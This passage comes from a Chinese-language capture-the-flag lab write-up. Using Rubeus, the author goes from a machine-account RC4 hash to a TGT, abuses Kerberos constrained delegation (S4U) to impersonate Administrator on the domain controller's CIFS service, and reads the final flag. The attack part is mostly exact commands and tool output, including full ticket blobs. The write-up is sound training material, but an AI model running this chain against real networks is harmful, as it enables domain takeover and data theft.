我们用Rubeus申请访问自身的服务票据

```
f7a58520605b44db4c5f68a5ed9ebd03
```

冒充SQL Server数据库服务的机器账户，向域控申请一个身份凭证(TGT)，假装自己是数据库服务器

```
C:\Users\sunsun\Desktop>.\Rubeus.exe asktgt /user:MSSQLSERVER$ /rc4:f7a58520605b44db4c5f68a5ed9ebd03 /domain:xiaorang.lab /dc:DC.xiaorang.lab /nowrap

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.3.3

[*] Action: Ask TGT

[*] Using rc4_hmac hash: f7a58520605b44db4c5f68a5ed9ebd03
[*] Building AS-REQ (w/ preauth) for: 'xiaorang.lab\MSSQLSERVER$'
[*] Using domain controller: 172.22.2.3:88
[+] TGT request successful!
[*] base64(ticket.kirbi):

      doIFmjCCBZagAwIBBaEDAgEWooIEqzCCBKdhggSjMIIEn6ADAgEFoQ4bDFhJQU9SQU5HLkxBQqIhMB+gAwIBAqEYMBYbBmtyYnRndBsMeGlhb3JhbmcubGFio4IEYzCCBF+gAwIBEqEDAgECooIEUQSCBE3sWGgAZz/JR5D5SteHFyXUk35xu+IND059lDQATV++l5HSq+J7K8CoZv40Po40TIzBHq6EZJKjxMnQ+90+0VcgazQAdLvhFwC2D6Bh4/dWf2gHujGDIqsJtm8YJe2SQqjbMIMhquGGUmKhTMs5yMKhKXR5CzQM0VzbfGLSumvkvMBPbAsaeeukEN2GPhBUmZWMAVfPqh2l+ofaQ583smZevc1RlUe5gKqFKeD3OPeYJk/zS//q6itEe/NFi/vNp5wLRMhB1wf2Wu7XhSw1kLRI218oIgmNKQwjBnId77QHOrdWK+UUkJ3hsfJHQMYodvn/QVC2Ogp3OecnXOklCUpZjobFiCbm8SDB7GwhNqgHIAFEVK/dz6VAZK/Kc5gRnJQz2i6wtZn8kit/olHl+XPPdgrfmaNGkVTRNZcWof1ID9ajmQ4ZteOtCJZfqeq2UgeGdzP7w2KAGi3uMXU3lP8Zy8WNf8aLjM4Zy3R6T+2IRpN9Fc5KQnCXt7FRQJvhjZJnLAZovVJLS6X3acMWpiLfSz/whDdG7rxgTk99ExdjAc6gSjeIIq6MdSLjbZzfSTpdAUAf6rvghA8aU1LpYGcI4g4Y042nZzBuZBzQz9D6keVC5kpbu5wTtpGT59xyRzQfoYwFUmJVAHZDK1E6t3ldqcihed+cm47uaOzI1hM8/CoBNsG/NEg5peJDdCvjyCL8Xqtv7Js2ubjf+fa49ZY/1KPMSWZxbmiLQYHEbLxR5L0z0eTbxqXrvBrv3H+MPyzLipNZg9/Iq60bVpcFRdG9EltV42cRoEBpwvVM39X5m7wr0uPoFNOEpSd3eMmRKPZ74e2+ZywX4VPz3tZ9LxEa3EtRK+64/keHUaa/xnane4OjxyhOKcG3laJKOJS7Ul1gFedxuuLAVOT+YGWBWXq+Ye+boONy4Z6rw4b1V1BFll7HsOScXU6/CcBooC1jEzWWz59H0Dhpfln4jC6NoUIrtn7gXIhoyOgZzqYm9lGB2q1GhW63lhTjYE9TjFrQDonvYKfQueSyZgapuxU6ej66Yl/UuA6jZasOUmgsFePhJOhxUTEcfnf2khgMPvX4mE4y5winlQQl+Upd+ENFllWXIkOV2rl5nNvd2+2vkTcyYhkuGMzFOQdKsbG+q7jVmOivCpz/pBWl0YhKFHkirDGULSVi2um1rDKOwF0JGTj1oPMAUpTc3VhoAqeP/4Pvc7b9g5Fqex4ViwfbvIVt8cYLYEraAamBy/iRxSj7Tq2GRPRbx+arinzqK87T5Z3YYKMRJ5bKhIUMk7i7P5UyLoV7wo5VLAAS8WvsEDDUYdUQ3jBJy0cW10w87UBeTzF50fXmJVeaZzfs8eoN2sQJrm22IvfCvnXSXfrY12+9mGcsqBLGRvEsoC6TMEx0j5srRnRXsJk+gbnh8cIVyqr9Q8b3ttuy26zVj37nbH3iAqiwbXmG629iRNOteORJF36jgdowgdegAwIBAKKBzwSBzH2ByTCBxqCBwzCBwDCBvaAbMBmgAwIBF6ESBBCTkRNlaWpx7oMl+imXZVzaoQ4bDFhJQU9SQU5HLkxBQqIZMBegAwIBAaEQMA4bDE1TU1FMU0VSVkVSJKMHAwUAQOEAAKURGA8yMDI2MDIxMjA3MTIwMlqmERgPMjAyNjAyMTIxNzEyMDJapxEYDzIwMjYwMjE5MDcxMjAyWqgOGwxYSUFPUkFORy5MQUKpITAfoAMCAQKhGDAWGwZrcmJ0Z3QbDHhpYW9yYW5nLmxhYg==

  ServiceName              :  krbtgt/xiaorang.lab
  ServiceRealm             :  XIAORANG.LAB
  UserName                 :  MSSQLSERVER$ (NT_PRINCIPAL)
  UserRealm                :  XIAORANG.LAB
  StartTime                :  2026/2/12 15:12:02
  EndTime                  :  2026/2/13 1:12:02
  RenewTill                :  2026/2/19 15:12:02
  Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
  KeyType                  :  rc4_hmac
  Base64(key)              :  k5ETZWlqce6DJfopl2Vc2g==
  ASREP (key)              :  F7A58520605B44DB4C5F68A5ED9EBD03
```

得到TGT，利用 AllowedToDelegate->Rubeus s4u->Administrator->CIFS/DC 的服务票据

```
C:\Users\sunsun\Desktop>.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:CIFS/DC.xiaorang.lab /dc:DC.xiaorang.lab /ptt /ticket:doIFmjCCBZagAwIBBaEDAgEWooIEqzCCBKdhggSjMIIEn6ADAgEFoQ4bDFhJQU9SQU5HLkxBQqIhMB+gAwIBAqEYMBYbBmtyYnRndBsMeGlhb3JhbmcubGFio4IEYzCCBF+gAwIBEqEDAgECooIEUQSCBE3sWGgAZz/JR5D5SteHFyXUk35xu+IND059lDQATV++l5HSq+J7K8CoZv40Po40TIzBHq6EZJKjxMnQ+90+0VcgazQAdLvhFwC2D6Bh4/dWf2gHujGDIqsJtm8YJe2SQqjbMIMhquGGUmKhTMs5yMKhKXR5CzQM0VzbfGLSumvkvMBPbAsaeeukEN2GPhBUmZWMAVfPqh2l+ofaQ583smZevc1RlUe5gKqFKeD3OPeYJk/zS//q6itEe/NFi/vNp5wLRMhB1wf2Wu7XhSw1kLRI218oIgmNKQwjBnId77QHOrdWK+UUkJ3hsfJHQMYodvn/QVC2Ogp3OecnXOklCUpZjobFiCbm8SDB7GwhNqgHIAFEVK/dz6VAZK/Kc5gRnJQz2i6wtZn8kit/olHl+XPPdgrfmaNGkVTRNZcWof1ID9ajmQ4ZteOtCJZfqeq2UgeGdzP7w2KAGi3uMXU3lP8Zy8WNf8aLjM4Zy3R6T+2IRpN9Fc5KQnCXt7FRQJvhjZJnLAZovVJLS6X3acMWpiLfSz/whDdG7rxgTk99ExdjAc6gSjeIIq6MdSLjbZzfSTpdAUAf6rvghA8aU1LpYGcI4g4Y042nZzBuZBzQz9D6keVC5kpbu5wTtpGT59xyRzQfoYwFUmJVAHZDK1E6t3ldqcihed+cm47uaOzI1hM8/CoBNsG/NEg5peJDdCvjyCL8Xqtv7Js2ubjf+fa49ZY/1KPMSWZxbmiLQYHEbLxR5L0z0eTbxqXrvBrv3H+MPyzLipNZg9/Iq60bVpcFRdG9EltV42cRoEBpwvVM39X5m7wr0uPoFNOEpSd3eMmRKPZ74e2+ZywX4VPz3tZ9LxEa3EtRK+64/keHUaa/xnane4OjxyhOKcG3laJKOJS7Ul1gFedxuuLAVOT+YGWBWXq+Ye+boONy4Z6rw4b1V1BFll7HsOScXU6/CcBooC1jEzWWz59H0Dhpfln4jC6NoUIrtn7gXIhoyOgZzqYm9lGB2q1GhW63lhTjYE9TjFrQDonvYKfQueSyZgapuxU6ej66Yl/UuA6jZasOUmgsFePhJOhxUTEcfnf2khgMPvX4mE4y5winlQQl+Upd+ENFllWXIkOV2rl5nNvd2+2vkTcyYhkuGMzFOQdKsbG+q7jVmOivCpz/pBWl0YhKFHkirDGULSVi2um1rDKOwF0JGTj1oPMAUpTc3VhoAqeP/4Pvc7b9g5Fqex4ViwfbvIVt8cYLYEraAamBy/iRxSj7Tq2GRPRbx+arinzqK87T5Z3YYKMRJ5bKhIUMk7i7P5UyLoV7wo5VLAAS8WvsEDDUYdUQ3jBJy0cW10w87UBeTzF50fXmJVeaZzfs8eoN2sQJrm22IvfCvnXSXfrY12+9mGcsqBLGRvEsoC6TMEx0j5srRnRXsJk+gbnh8cIVyqr9Q8b3ttuy26zVj37nbH3iAqiwbXmG629iRNOteORJF36jgdowgdegAwIBAKKBzwSBzH2ByTCBxqCBwzCBwDCBvaAbMBmgAwIBF6ESBBCTkRNlaWpx7oMl+imXZVzaoQ4bDFhJQU9SQU5HLkxBQqIZMBegAwIBAaEQMA4bDE1TU1FMU0VSVkVSJKMHAwUAQOEAAKURGA8yMDI2MDIxMjA3MTIwMlqmERgPMjAyNjAyMTIxNzEyMDJapxEYDzIwMjYwMjE5MDcxMjAyWqgOGwxYSUFPUkFORy5MQUKpITAfoAMCAQKhGDAWGwZrcmJ0Z3QbDHhpYW9yYW5nLmxhYg==

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.3.3

[*] Action: S4U

[*] Action: S4U

[*] Building S4U2self request for: 'MSSQLSERVER$@XIAORANG.LAB'
[*] Using domain controller: DC.xiaorang.lab (172.22.2.3)
[*] Sending S4U2self request to 172.22.2.3:88
[+] S4U2self success!
[*] Got a TGS for 'Administrator' to 'MSSQLSERVER$@XIAORANG.LAB'
[*] base64(ticket.kirbi):

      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
      VkVSJA==

[*] Impersonating user 'Administrator' to target SPN 'CIFS/DC.xiaorang.lab'
[*] Building S4U2proxy request for service: 'CIFS/DC.xiaorang.lab'
[*] Using domain controller: DC.xiaorang.lab (172.22.2.3)
[*] Sending S4U2proxy request to domain controller 172.22.2.3:88
[+] S4U2proxy success!
[*] base64(ticket.kirbi) for SPN 'CIFS/DC.xiaorang.lab':

      doIGhjCCBoKgAwIBBaEDAgEWooIFlTCCBZFhggWNMIIFiaADAgEFoQ4bDFhJQU9SQU5HLkxBQqIiMCCg
      AwIBAqEZMBcbBENJRlMbD0RDLnhpYW9yYW5nLmxhYqOCBUwwggVIoAMCARKhAwIBBKKCBToEggU2C3E6
      W6MyiaF0ZJIb5PS+W2/92hnzCpPXyVs/Ei1NshCg0o7ZOTcwDhpEz0kfisRYcmL9u37683ObqiAOw+QF
      OsRm9qijzjskg40iMTCGvYzOElYXHAoMblvIhBYysJ7mouUwbLPgaxnOtLmhgtA8PQzxLk7iQ4gTE1cq
      cUqk0joh9Gro4tSEjTkQFMoPeCVeJkDj+dOMgYS1y8h4pFFQY9K+Re1RDcCfqTtjEfGdnf5RL2IzzeSE
      02WRLFhLf3FXSR4P/m5OrhbJWFGRj7M2mmTOW57Ceb2s6Y2yNDwFSRsCVlbZBN5KQDpC/bNaTx/pIMgN
      RLAIYMo5ePV7D679IUVsXtjVocS6s0Ut0NMyW/UukFgzIEYXz42bYx7zrI/auZ52lU5Fajh2MBew4UaI
      krZu4sWJzYoY/ck1r9dAnvhSccJsbklvVLeJ14DP234fqHA25lHDTWqnZYXVX57PONyrs3/mLd4qRb1v
      eRhXGg/kkkbBvJIXNtBVOO1WBd6xeiOHcF9zs4Ql+e32gTmQQoB3db1Dg8rIjF3pCrmqK3R9VrhpgQPy
      L+buIsrt1b3a7iSfozEOKAIB3HHpOJl6WkRof/IVjXUmt3ACoue2SxSXFnN6FTfdWNU6Zp2+KbZl0jf8
      G8HGXotvLjRG7w0/JQQfozjEawpt4RSawohY59QEq+J26haeqnfA/euSMgq51CWWoWL6wOYdrMKFEPmk
      YQmdPbz80qPwVcOAnq5MkDs8eDncRB2PjXq8h+Ggdx7HZMToZ4dHwzyLcTP+wlBYJxpbiU3Zog5tVLlT
      4XKH2vTSaLfETMj53TBSuACxQuJdu8QdVJrWG5pcebs8ykc13OMt6K4awSnNLbnetc3aw6FSx9G6T00o
      AF52+PvwSxiB2LJgiZnJeznCJAd/kbvw1kc6RJgmQJVt0cT4zn+cYhiX7eNo4eH0lnT684hf8NJ0IsOC
      c1C5t7z68z/xHbcMSR3YbMy7qMtQ6RcsrxM9dsukVnuyRs0b8V1CangAm1zffu4+koWgbgzBzXnPOmfJ
      RzmV7T+ShoKc0XZjHxt7r9L6XroOrtMvKU6spnWI4i6a8QU8PC7puIJ6iW/TgpAu4M3k/G+Ujhv/Y09V
      Kbj+EHFF+Po6cWZZQ/Q/+Jwuq5LrnJHhb9CHdVCIIYoJuXiRjQPAoiFntfhY9z4sz5s9Ulv9ikkNX7fZ
      HMkTMj8pwDxO4g3KEI+1OxNiiFVcw5oKLizaWzg+hAPcICRCfGvH31SdvO1rO1JyXvTu2/gLn4SNCE5A
      XbugAuLaeGqOMbx4QDUlJoNm+fHtHeTnccpEc1hPUQX0YddBXWxzez1/JMgf+xiKCNK0fWBmTw0tAYEC
      N3MSVeqEFhjSo354xRfo+x2OGLpW87GqVzFMaouaYtWsc+34d3rAH4sny3V0BUmXH3EaEZqJ40DwL5H9
      5KAUykeffK9Y6TJ4aRD8yvmazR+iA9AGKm9MK8akhnA70yuM5PjnfAPAFwQnqJSN1IuVR3d57NI18KAz
      fSi5VoUuS8Zid6hdmhrCGcFY550lTtAhow1XMeHio66/yx1eUZ0NWklRV5pFRTGxz9/DImZ/kcPtynNe
      rBNM5PzoQkretB+klzzdMh9xVXmLpGS/stHqu9htrzuIRIqXb63BEFGluUWPR+bQQAMFI4l07JjZvw64
      puWM1WVcDsbt1zAB5s9y0thw+QqwAAYEsKUaPlIdyA7jKvrAigw6HSn9ZCIWOfhMvBaRjZNZMNhxK8i9
      CFkLYmn3npdGVS6jgdwwgdmgAwIBAKKB0QSBzn2ByzCByKCBxTCBwjCBv6AbMBmgAwIBEaESBBBU3bLh
      2wYUelXzC1ZgdhnOoQ4bDFhJQU9SQU5HLkxBQqIaMBigAwIBCqERMA8bDUFkbWluaXN0cmF0b3KjBwMF
      AEClAAClERgPMjAyNjAyMTIwNzE0MjVaphEYDzIwMjYwMjEyMTcxMjAyWqcRGA8yMDI2MDIxOTA3MTIw
      MlqoDhsMWElBT1JBTkcuTEFCqSIwIKADAgECoRkwFxsEQ0lGUxsPREMueGlhb3JhbmcubGFi
[+] Ticket successfully imported!
```

生成完票据 → 直接注入当前内存了，所以可以用拿到的管理员权限去读取 DC 上的文件，直接拿flag

![](./images/17.png)

```
C:\Users\sunsun\Desktop>type \\DC.xiaorang.lab\C$\Users\Administrator\flag\flag04.txt
 ######:                                               ###   ######:                             ##
 #######                         ##                   :###   #######                             ##
 ##   :##                        ##                  .####   ##   :##                            ##
 ##    ##   ##.####  ##    ##  #######    .####:     ##.##   ##    ##   .####.    :####     :###.##
 ##   :##   #######  ##    ##  #######   .######:   :#: ##   ##   :##  .######.   ######   :#######
 #######.   ###.     ##    ##    ##      ##:  :##  .##  ##   #######:  ###  ###   #:  :##  ###  ###
 #######.   ##       ##    ##    ##      ########  ##   ##   ######    ##.  .##    :#####  ##.  .##
 ##   :##   ##       ##    ##    ##      ########  ########  ##   ##.  ##    ##  .#######  ##    ##
 ##    ##   ##       ##    ##    ##      ##        ########  ##   ##   ##.  .##  ## .  ##  ##.  .##
 ##   :##   ##       ##:  ###    ##.     ###.  :#       ##   ##   :##  ###  ###  ##:  ###  ###  ###
 ########   ##        #######    #####   .#######       ##   ##    ##: .######.  ########  :#######
 ######     ##         ###.##    .####    .#####:       ##   ##    ###  .####.     ###.##   :###.##

Well done hacking!
This is the final flag, you deserve it!

flag04: flag{055d9762-3e81-4d5a-9df0-1d82b9965c88}
```

![](./images/18.webp)
